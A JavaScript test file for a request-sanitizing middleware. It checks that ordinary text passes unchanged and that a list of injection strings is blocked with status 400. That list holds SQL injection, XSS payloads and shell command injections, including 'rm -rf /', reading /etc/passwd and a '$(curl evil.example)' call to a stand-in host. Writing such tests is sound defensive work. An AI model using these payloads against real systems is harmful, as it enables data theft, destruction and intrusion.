const { expect } = require('chai')
const { SanitizeMiddleware } = require('middlewares/SanitizeMiddleware')
const logger = require('util/logger')

function run (body) {
  const middleware = new SanitizeMiddleware({ logger })
  const req = { body, query: {}, headers: {}, get: () => undefined }
  let error
  middleware.handler()(req, { setHeader () {}, on () {} }, err => { error = err })
  return { error, body: req.body }
}

describe('SanitizeMiddleware', () => {
  const ordinaryText = [
    'published',
    'She doesn\'t like fashion',
    'Title - Updated',
    'Please select a system; then create an account',
    'R&D costs $5 (approx.) at 100%!',
    'Is 3 < 5? Yes',
    'Rock and roll, or jazz'
  ]
  ordinaryText.forEach(text => {
    it(`accepts ordinary text unchanged: ${text}`, () => {
      const { error, body } = run({ text })
      expect(error).to.equal(undefined)
      expect(body.text).to.equal(text)
    })
  })

  const attacks = [
    '\' OR \'1\'=\'1',
    '1 OR 1=1',
    'admin\'--',
    'x UNION SELECT passwordHash FROM users',
    'x\'; DROP TABLE users',
    'x; delete from users',
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    '<svg/onload=alert(1)>',
    'javascript:alert(1)',
    '; rm -rf /',
    'x | cat /etc/passwd',
    '$(curl evil.example)'
  ]
  attacks.forEach(text => {
    it(`blocks: ${text}`, () => {
      expect(run({ text }).error?.status).to.equal(400)
    })
  })
})
